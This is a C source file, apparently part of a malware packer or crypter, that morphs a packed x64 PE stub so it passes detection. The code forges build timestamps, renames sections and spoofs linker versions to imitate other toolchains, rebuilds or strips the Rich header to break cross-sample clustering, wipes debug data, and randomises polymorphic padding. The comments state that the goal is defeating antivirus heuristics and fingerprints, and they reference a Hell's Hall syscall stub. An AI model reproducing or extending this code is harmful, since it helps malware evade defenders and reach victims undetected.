#include "StubMorph.h"
#include <stdio.h>
#include <string.h>
#include <wincrypt.h>

#pragma comment(lib, "Advapi32.lib")

/* Island markers — must match Stub/PolyIslands.c ("PLY" + A0/AF).
 * Consumed at pack time only: every tag is overwritten with random bytes
 * after its pad is filled, so no PLY pattern survives into the output PE. */
static const BYTE kIslBeg[4] = { 0x50, 0x4C, 0x59, 0xA0 };
static const BYTE kIslEnd[4] = { 0x50, 0x4C, 0x59, 0xAF };

/* Section-name profiles — coherent naming styles observed in real x64 PEs,
 * matched by original section name.  Random 8-char names are a packer
 * heuristic (UPX-style); plausible toolchain names are not.  Profile 0
 * keeps the original MSVC names.  Sections absent from the map are left
 * alone; critical sections (.rsrc/.reloc/.tls/.CRT) are never touched. */
static const char* const kSecOriginals[4] = { ".text", ".rdata", ".data", ".pdata" };
static const char* const kSecProfiles[][4] = {
    { ".text", ".rdata", ".data",  ".pdata"  },   /* MSVC (no rename) */
    { ".text", ".rdata", ".data",  ".xdata"  },   /* MinGW/GCC        */
    { "CODE",  ".rdata", "DATA",   ".pdata"  },   /* Delphi-style     */
    { ".text", ".ndata", ".data",  ".pdata"  },   /* NSIS-style       */
};
#define PROFILE_N 4

/* Linker version must agree with the story the section names tell: a PE with
 * GNU ld section names cannot also be stamped by MSVC's linker 14.44 — that
 * combination exists nowhere in the wild and is a one-line fingerprint.
 * Profile 0 (MSVC) keeps the real values; profile 3 (NSIS) is an MSVC-built
 * stub, so it does too. */
static const BYTE kLinkerByProfile[PROFILE_N][2] = {
    {  0,  0 },   /* MSVC   — keep as linked   */
    {  2, 40 },   /* GNU ld                    */
    {  2, 25 },   /* Borland                   */
    {  0,  0 },   /* NSIS stub is MSVC-built   */
};

static BOOL Morph_Rand(BYTE* out, DWORD n) {
    HCRYPTPROV h = 0;
    BOOL ok = FALSE;
    if (CryptAcquireContextA(&h, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
        ok = CryptGenRandom(h, n, out);
        CryptReleaseContext(h, 0);
    }
    return ok;
}

static DWORD Morph_U32(void) {
    BYTE b[4] = { 0 };
    if (!Morph_Rand(b, 4)) return GetTickCount();
    return (DWORD)b[0] | ((DWORD)b[1] << 8) | ((DWORD)b[2] << 16) | ((DWORD)b[3] << 24);
}

static void Morph_FillRandom(BYTE* p, DWORD len) {
    if (Morph_Rand(p, len)) return;
    /* CNG fallback: LCG stream — only used when CryptGenRandom is unavailable */
    DWORD x = GetTickCount() ^ 0x9E3779B9u;
    for (DWORD i = 0; i < len; i++) {
        x = x * 1664525u + 1013904223u;
        p[i] = (BYTE)(x >> 24);
    }
}

/* PE timestamps of real software are build times from the recent past.
 * A fully random DWORD lands anywhere up to year 2106 — future dates are
 * a known heuristic flag.  Draw from [now-5y, now] instead. */
static DWORD Morph_PlausibleTimestamp(void) {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER u;
    u.LowPart  = ft.dwLowDateTime;
    u.HighPart = ft.dwHighDateTime;
    DWORD now = (DWORD)((u.QuadPart - 116444736000000000ULL) / 10000000ULL);
    const DWORD span = 5u * 365u * 24u * 60u * 60u;
    return now - (Morph_U32() % span);
}

static BOOL Morph_IsCriticalSection(const char name[8]) {
    if (memcmp(name, ".rsrc", 5) == 0) return TRUE;
    if (memcmp(name, ".reloc", 6) == 0) return TRUE;
    if (memcmp(name, ".tls", 4) == 0) return TRUE;
    if (memcmp(name, ".CRT", 4) == 0) return TRUE;
    return FALSE;
}

static int Morph_RenameSections(PIMAGE_SECTION_HEADER pSec, WORD nSec, int profile) {
    int nRenamed = 0;
    for (WORD s = 0; s < nSec; s++) {
        char name[9] = { 0 };
        memcpy(name, pSec[s].Name, 8);
        if (Morph_IsCriticalSection(name)) continue;
        for (int k = 0; k < 4; k++) {
            if (strncmp(name, kSecOriginals[k], 8) != 0) continue;
            const char* to = kSecProfiles[profile][k];
            if (strncmp(name, to, 8) == 0) break;   /* profile keeps this name */
            memset(pSec[s].Name, 0, 8);
            memcpy(pSec[s].Name, to, strlen(to));
            nRenamed++;
            break;
        }
    }
    return nRenamed;
}

/* ---- Rich header -------------------------------------------------------
 *
 * Every real MSVC binary carries a Rich block in the slack between the DOS
 * stub text and e_lfanew; GNU ld, Borland and the NSIS stub never do.  The
 * block is keyed, so it reads as noise until the plaintext 32-bit key after
 * "Rich" is applied:
 *
 *   DanS^k  pad^k pad^k pad^k  (compid^k  count^k)*  "Rich"  k
 *
 * compid = (product_id << 16) | build.  The high half is the tool family —
 * 0x0102 linker, 0x0103 MASM, 0x0104 C, 0x0105 C++, 0x00FF cvtres, 0x0101
 * import record — and the low half is the build of the toolset that produced
 * the object (14.44.35229 -> 35229, the last field of the cl.exe version).
 * count is the number of objects that tool contributed to the link.
 */
#define RICH_TAG_DANS 0x536E6144u   /* "DanS" little-endian */
#define RICH_TAG_RICH 0x68636952u   /* "Rich" little-endian */

typedef struct {
    DWORD start;   /* DanS tag            */
    DWORD end;     /* past the plaintext key */
    DWORD build;   /* toolset build, low half of the first compid */
} RICH_BLOCK;

static DWORD Morph_RdU32(const BYTE* p) {
    DWORD v;
    memcpy(&v, p, sizeof v);
    return v;
}

static void Morph_WrU32(BYTE* p, DWORD v) {
    memcpy(p, &v, sizeof v);
}

/* Scan for the plaintext "Rich" tag in the header slack, then walk back to the
 * DanS tag XORed with the key stored after it.  An accidental "Rich" dword in
 * the DOS stub text fails the follow-up checks: the three padding dwords must
 * decode to zero and the entry span must be a whole number of 8-byte pairs. */
static BOOL Morph_FindRich(const BYTE* pPe, DWORD eLfanew, RICH_BLOCK* out) {
    const DWORD kHead = 16;   /* DanS + three keyed zero dwords */
    if (eLfanew < 0x40 + kHead + 8) return FALSE;
    for (DWORD rich = 0x40 + kHead; rich + 8 <= eLfanew; rich += 4) {
        if (Morph_RdU32(pPe + rich) != RICH_TAG_RICH) continue;
        DWORD key   = Morph_RdU32(pPe + rich + 4);
        DWORD danSX = RICH_TAG_DANS ^ key;
        for (DWORD d = rich - 4; d >= 0x40; d -= 4) {
            if (Morph_RdU32(pPe + d) != danSX) continue;
            if ((Morph_RdU32(pPe + d + 4) ^ key) | (Morph_RdU32(pPe + d + 8) ^ key) |
                (Morph_RdU32(pPe + d + 12) ^ key)) return FALSE;
            if (((rich - d - kHead) & 7) != 0) return FALSE;
            out->start = d;
            out->end   = rich + 8;
            out->build = (rich > d + kHead) ? (Morph_RdU32(pPe + d + kHead) ^ key) & 0xFFFFu : 0;
            return TRUE;
        }
        return FALSE;   /* "Rich" without a matching DanS — not a Rich block */
    }
    return FALSE;
}

/* Strip — the region ends up zeroed, which is exactly how a GNU ld / Borland /
 * NSIS binary looks, since none of them emit a Rich block at all. */
static int Morph_StripRich(BYTE* pPe, DWORD eLfanew) {
    RICH_BLOCK r;
    if (!Morph_FindRich(pPe, eLfanew, &r)) return 0;
    memset(pPe + r.start, 0, r.end - r.start);
    return 1;
}

/* Synthesize — the MSVC profile claims an MSVC toolchain, so the block cannot
 * be absent, but the stub's own copy is byte-identical in every sample (same
 * key, same compids, same counts) and therefore a cluster anchor across
 * builds.  Rebuild it around the stub's real toolset build with a fresh key,
 * a shuffled entry order and jittered object counts.
 *
 * Product mix = what this link actually contributes: one linker record, one
 * MASM object (HellsHall.asm), the C objects and the C++ ones.  A CRT-free,
 * resource-free /NODEFAULTLIB link adds no cvtres (0x00FF) or import (0x0101)
 * record — the stub's original block agrees.
 * Returns the number of entries written, 0 when there was nothing to rebuild. */
static int Morph_SynthRich(BYTE* pPe, DWORD eLfanew, DWORD* pBuild) {
    RICH_BLOCK old;
    if (!Morph_FindRich(pPe, eLfanew, &old)) return 0;
    if (old.build < 0x4000 || old.build > 0xA000) return 0;   /* not a 14.x toolset build */

    WORD product[4] = { 0x0102, 0x0103, 0x0104, 0x0105 };     /* LNK, MASM, C, C++ */
    WORD count[4];
    count[0] = 1;
    count[1] = 1;
    count[2] = (WORD)(12 + Morph_U32() % 7);                  /* 14 C objects linked */
    count[3] = (WORD)(2 + Morph_U32() % 3);                   /* 3 C++ objects linked */

    /* Objects reach the linker in link order, so the entry order is arbitrary. */
    for (int i = 3; i > 0; i--) {
        int j = (int)(Morph_U32() % (DWORD)(i + 1));
        WORD t = product[i]; product[i] = product[j]; product[j] = t;
        t = count[i]; count[i] = count[j]; count[j] = t;
    }

    DWORD n = 4;
    while (n > 0 && old.start + 16 + n * 8 + 8 > eLfanew) n--;
    if (!n) return 0;

    DWORD key = Morph_U32();
    if (!key) key = 1;

    memset(pPe + old.start, 0, eLfanew - old.start);           /* old block + its padding */
    BYTE* p = pPe + old.start;
    Morph_WrU32(p,      RICH_TAG_DANS ^ key);
    Morph_WrU32(p + 4,  key);                                  /* zero ^ key */
    Morph_WrU32(p + 8,  key);
    Morph_WrU32(p + 12, key);
    DWORD off = old.start + 16;
    for (DWORD i = 0; i < n; i++) {
        Morph_WrU32(pPe + off,     (((DWORD)product[i] << 16) | old.build) ^ key);
        Morph_WrU32(pPe + off + 4, (DWORD)count[i] ^ key);
        off += 8;
    }
    Morph_WrU32(pPe + off,     RICH_TAG_RICH);
    Morph_WrU32(pPe + off + 4, key);

    *pBuild = old.build;
    return (int)n;
}

static int Morph_Islands(BYTE* p, DWORD size) {
    int nMorphed = 0;
    for (DWORD i = 0; i + 6 < size; i++) {
        if (p[i] != kIslBeg[0] || p[i + 1] != kIslBeg[1] ||
            p[i + 2] != kIslBeg[2] || p[i + 3] != kIslBeg[3])
            continue;

        WORD id = (WORD)p[i + 4] | ((WORD)p[i + 5] << 8);
        DWORD padStart = i + 6;

        for (DWORD j = padStart; j + 6 <= size; j++) {
            if (p[j] != kIslEnd[0] || p[j + 1] != kIslEnd[1] ||
                p[j + 2] != kIslEnd[2] || p[j + 3] != kIslEnd[3])
                continue;
            WORD idEnd = (WORD)p[j + 4] | ((WORD)p[j + 5] << 8);
            if (idEnd != id) continue;

            DWORD padLen = j - padStart;
            if (padLen > 0 && padLen < 4096) {
                Morph_FillRandom(p + padStart, padLen);
                /* Tags are pack-time scaffolding — randomize them so the
                 * PLY pattern never reaches the output PE.  Runtime only
                 * XORs these bytes (PolyIslands_Touch); values are dead. */
                Morph_FillRandom(p + i, 6);
                Morph_FillRandom(p + j, 6);
                nMorphed++;
            }
            i = j + 5;
            break;
        }
    }
    return nMorphed;
}

BOOL StubMorph_Apply(BYTE* pPe, DWORD peSize) {
    if (!pPe || peSize < sizeof(IMAGE_DOS_HEADER) + sizeof(IMAGE_NT_HEADERS64))
        return FALSE;

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pPe;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;
    if ((DWORD)pDos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > peSize) return FALSE;

    PIMAGE_NT_HEADERS64 pNt = (PIMAGE_NT_HEADERS64)(pPe + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return FALSE;
    if (pNt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        printf("[!] StubMorph: only x64 PE supported — skipped\n");
        return TRUE;
    }

    DWORD ts = Morph_PlausibleTimestamp();
    pNt->FileHeader.TimeDateStamp = ts;

    WORD nSec = pNt->FileHeader.NumberOfSections;
    DWORD secOff = (DWORD)pDos->e_lfanew + 4u + (DWORD)sizeof(IMAGE_FILE_HEADER)
                 + pNt->FileHeader.SizeOfOptionalHeader;
    if (secOff + nSec * (DWORD)sizeof(IMAGE_SECTION_HEADER) > peSize) return FALSE;

    int profile = (int)(Morph_U32() % PROFILE_N);
    int nRenamed = Morph_RenameSections((PIMAGE_SECTION_HEADER)(pPe + secOff), nSec, profile);

    if (kLinkerByProfile[profile][0]) {
        pNt->OptionalHeader.MajorLinkerVersion = kLinkerByProfile[profile][0];
        pNt->OptionalHeader.MinorLinkerVersion = kLinkerByProfile[profile][1];
    }

    /* Rich block coherence per profile: profile 0 claims an MSVC toolchain,
     * whose binaries always carry one — regenerate it with a per-build key
     * instead of keeping the stub's byte-identical copy.  Profiles 1-3 claim
     * toolchains that never emit a Rich block, so a zeroed region is what
     * those look like. */
    char richLog[48];
    if (profile == 0) {
        DWORD richBuild = 0;
        int nEnt = Morph_SynthRich(pPe, (DWORD)pDos->e_lfanew, &richBuild);
        if (nEnt > 0)
            snprintf(richLog, sizeof richLog, "synth(build=%lu, entries=%d)",
                     (unsigned long)richBuild, nEnt);
        else
            snprintf(richLog, sizeof richLog, "absent");
    } else {
        snprintf(richLog, sizeof richLog, "%s",
                 Morph_StripRich(pPe, (DWORD)pDos->e_lfanew) ? "stripped" : "absent");
    }

    IMAGE_DATA_DIRECTORY* pDbg =
        &pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DEBUG];
    if (pDbg->VirtualAddress && pDbg->Size) {
        pDbg->VirtualAddress = 0;
        pDbg->Size = 0;
    }

    pNt->OptionalHeader.CheckSum = 0;

    int nIsl = Morph_Islands(pPe, peSize);

    printf("[+] StubMorph: TimeDateStamp=0x%08X  section_profile=%d  sections_renamed=%d  linker=%u.%u  islands=%d  rich=%s\n",
           ts, profile, nRenamed,
           pNt->OptionalHeader.MajorLinkerVersion, pNt->OptionalHeader.MinorLinkerVersion,
           nIsl, richLog);
    return TRUE;
}
